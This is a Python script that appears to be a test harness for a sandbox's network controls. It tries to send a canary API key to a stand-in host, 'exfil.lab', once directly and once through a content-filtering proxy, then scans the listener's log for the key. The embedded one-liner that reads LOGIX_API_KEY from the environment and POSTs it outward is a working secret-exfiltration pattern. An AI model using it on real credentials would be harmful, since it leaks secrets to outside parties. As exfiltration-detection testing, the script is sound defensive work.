import json
from pathlib import Path
import socket
import subprocess
import time

from run_experiments import E, ENV, ROOT, SUB, load_canary, run

load_canary()
ENV['D24_LISTENER_PORT'] = '8098'
cfg = json.loads(Path('lab/srt-allow.json').read_text())
cfg['network']['allowedDomains'] = ['exfil.lab', '127.0.0.1:8098', '127.0.0.1:8100']
settings = SUB / 'srt-content-allowed.json'
settings.write_text(json.dumps(cfg, indent=2) + '\n')
code = ('import os,urllib.request,sys; '
        'body=os.environ["LOGIX_API_KEY"] if sys.argv[2]=="canary" else "ping"; '
        'print(urllib.request.urlopen(sys.argv[1],data=body.encode(),timeout=3).status)')


def ready(port):
    for _ in range(50):
        try:
            with socket.create_connection(('127.0.0.1', port), .1):
                return
        except OSError:
            time.sleep(.1)
    raise RuntimeError(f'port {port} not ready')


def request(name, port, body):
    return run(name, ['srt', '--settings', str(settings), '--', 'python3', '-c', code,
                      f'http://exfil.lab:{port}/collect', body])


for stage in ('direct', 'filtered'):
    path = E / f'content-{stage}-listener.txt'
    output = path.open('w')
    err = (E / f'content-{stage}-listener-stderr.txt').open('w')
    listener = subprocess.Popen(['python3', 'lab/listener.py', '8098'], env=ENV, stdout=output, stderr=err)
    proxy = None
    proxy_log = None
    try:
        ready(8098)
        if stage == 'direct':
            request('content-positive-direct', 8098, 'canary')
        else:
            proxy_log = (E / 'content-filter-decisions.txt').open('w')
            proxy = subprocess.Popen(['python3', str(SUB / 'content_proxy.py')], env=ENV,
                                      stdout=proxy_log, stderr=subprocess.STDOUT)
            ready(8100)
            request('content-filter-deny', 8100, 'canary')
            request('content-filter-benign', 8100, 'ping')
        run(f'content-{stage}-scan', ['python3', 'secrets/canary.py', 'scan', str(path)])
    finally:
        if proxy:
            proxy.terminate()
            proxy.wait(timeout=5)
            proxy_log.close()
        listener.terminate()
        listener.wait(timeout=5)
        output.close()
        err.close()
